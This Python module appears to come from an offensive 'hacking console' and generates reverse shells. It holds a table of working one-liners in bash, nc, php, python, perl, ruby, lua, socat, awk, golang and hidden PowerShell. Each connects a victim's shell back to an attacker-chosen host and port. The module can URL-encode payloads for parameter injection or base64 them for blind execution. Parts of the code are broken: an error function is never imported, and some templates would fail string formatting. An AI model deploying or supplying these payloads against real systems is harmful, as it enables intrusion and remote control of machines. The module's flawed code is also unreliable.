# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/payload_gen.py — REPLACE. More types, obfuscation variants, URL-encode option.
from core.colors import emit, C, module, info, success, divider

MODULE_INFO = {
    "name": "payload_gen",
    "category": "payload",
    "description": "Reverse-shell payloads — bash/php/python/perl/nc/powershell/golang/awk",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "LHOST": "127.0.0.1",
    "LPORT": "4444",
    "TYPE": "bash",
    "ENCODE": "no",     # yes = URL-encode (for injection into params)
    "B64": "no",        # yes = base64-encode (for blind execution)
}
REQUIRED = ["LHOST", "LPORT", "TYPE"]

PAYLOADS = {
    "bash": "bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1",
    "bash_alt": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
    "php": "php -r '$sock=fsockopen(\"{LHOST}\",{LPORT});exec(\"/bin/sh -i <&3 >&3 2>&3\");'",
    "php_alt": "php -r '$s=fsockopen(\"{LHOST}\",{LPORT});$p=proc_open(\"/bin/sh -i\",array(0=>$s,1=>$s,2=>$s),$x);'",
    "python": "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"])'",
    "python_pty": "python3 -c 'import pty,socket,os;s=socket.socket();s.connect((\"{LHOST}\",{LPORT}));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn(\"/bin/sh\")'",
    "nc": "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {LHOST} {LPORT} >/tmp/f",
    "nc_e": "nc -e /bin/sh {LHOST} {LPORT}",
    "perl": "perl -e 'use Socket;$i=\"{LHOST}\";$p={LPORT};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");};'",
    "ruby": "ruby -rsocket -e 'f=TCPSocket.open(\"{LHOST}\",{LPORT}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'",
    "lua": "lua -e \"require('socket');require('os');t=socket.tcp();t:connect('{LHOST}','{LPORT}');os.execute('/bin/sh -i <&3 >&3 2>&3');\"",
    "socat": "socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:{LHOST}:{LPORT}",
    "awk": "awk 'BEGIN {{s=\"/inet/tcp/0/{LHOST}/{LPORT}\";while(42){{do{{printf \"shell> \" |& s;if((s |& getline c)<=0)break;if(c){while((c |& getline)>0)print $0 |& s;close(c)}}}}while(c!=\"exit\")}}}}' /bin/sh -i",
    "golang": "echo 'package main;import\"os/exec\";import\"net\";func main(){c,_:=net.Dial(\"tcp\",\"{LHOST}:{LPORT}\");f:=exec.Command(\"/bin/sh\");f.Stdin=c;f.Stdout=c;f.Stderr=c;f.Run()}' > /tmp/t.go && go run /tmp/t.go && rm /tmp/t.go",
    "powershell": "powershell -NoP -NonI -W Hidden -Exec Bypass -Command \"$c=New-Object System.Net.Sockets.TCPClient('{LHOST}',{LPORT});$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1 | Out-String );$sb2=$sb+'PS '+ (pwd).Path + '> ';$sbt=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sbt,0,$sbt.Length);$s.Flush()};$c.Close()\"",
    "powershell_b64": "See TYPE=powershell and pipe through `iconv -f UTF-8 -t UTF-16LE | base64 -w0`",
}


def _encode_url(s):
    import urllib.parse
    return urllib.parse.quote(s, safe="")


def _encode_b64(s):
    import base64
    return base64.b64encode(s.encode()).decode()


def run(options, findings=None):
    lhost = options["LHOST"].strip()
    lport = str(options["LPORT"]).strip()
    ptype = options["TYPE"].strip().lower()
    encode_url = options.get("ENCODE", "no").lower() == "yes"
    encode_b64 = options.get("B64", "no").lower() == "yes"

    module("REVERSE SHELL PAYLOAD GENERATOR")
    info(f"type: {ptype}  |  LHOST: {lhost}  |  LPORT: {lport}")

    if ptype not in PAYLOADS:
        err(f"unknown type '{ptype}'")
        info(f"available: {', '.join(sorted(PAYLOADS.keys()))}")
        return

    payload = PAYLOADS[ptype].format(LHOST=lhost, LPORT=lport)

    divider()
    emit(payload)
    divider()

    if encode_url:
        info("URL-encoded:")
        emit(_encode_url(payload))
        divider()

    if encode_b64:
        info("base64-encoded:")
        emit(_encode_b64(payload))
        divider()

    info("listener: start listener_tcp on the same LHOST:LPORT BEFORE pasting this")
    info("next: quick listener_tcp 0.0.0.0 LPORT=" + lport)